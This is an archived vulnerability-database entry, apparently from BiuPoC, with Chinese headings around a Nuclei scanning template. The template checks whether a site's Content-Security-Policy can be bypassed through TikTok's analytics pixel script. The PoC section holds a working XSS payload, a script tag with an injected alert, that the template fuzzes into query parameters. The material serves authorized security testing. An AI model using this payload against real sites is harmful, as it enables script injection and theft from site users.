---
title: 'tiktok-analytics-csp-bypass: Content-Security-Policy Bypass - TikTok Analytics'
cve: ''
severity: 中危
type: ''
vendor: ''
product: TikTok Analytics
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/tiktok-analytics-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/4b00ZLyRYUQ5f4mk2sI6-E7XItCGERGZHxZZw1jZn1ADS8JGsSpPeQReaM33jY1S3hs0BmrG2GWKlw9rietptnVTQJaYMpN3UUgkTp6ON-HkFeqCB0U_TgHmW5e3
references:
- https://github.com/antiwork/gumroad/issues/5001
- https://marcoaures.ch/en/social-media-pixel-external-tools-and-csp/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://payatu.com/blog/content-security-policy/
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# tiktok-analytics-csp-bypass: Content-Security-Policy Bypass - TikTok Analytics

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4b00ZLyRYUQ5f4mk2sI6-E7XItCGERGZHxZZw1jZn1ADS8JGsSpPeQReaM33jY1S3hs0BmrG2GWKlw9rietptnVTQJaYMpN3UUgkTp6ON-HkFeqCB0U_TgHmW5e3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：TikTok Analytics
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: tiktok-analytics-csp-bypass

info:
  name: Content-Security-Policy Bypass - TikTok Analytics
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,tiktok-analytics,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "tiktok.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: tiktok_analytics_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://analytics.tiktok.com/i18n/pixel/sdk.js?sdkid=%22-alert`1`-%22"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "tiktok_analytics_csp_xss == true"
# digest: 490a0046304402206ae46fb8a86deac35ecc086851f1fa544fb75378179b037266444287a4eb728502201b0a4c8385a8010f03269d88ac971db3f897abde8df85f4394a1b5e1dd7871ee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tiktok-analytics-csp-bypass-content-security-policy-bypass-tiktok-analytics.yaml`](../../pocs/2025/2025_tiktok-analytics-csp-bypass-content-security-policy-bypass-tiktok-analytics.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/tiktok-analytics-csp-bypass.yaml
- https://github.com/antiwork/gumroad/issues/5001
- https://marcoaures.ch/en/social-media-pixel-external-tools-and-csp/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://payatu.com/blog/content-security-policy/
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
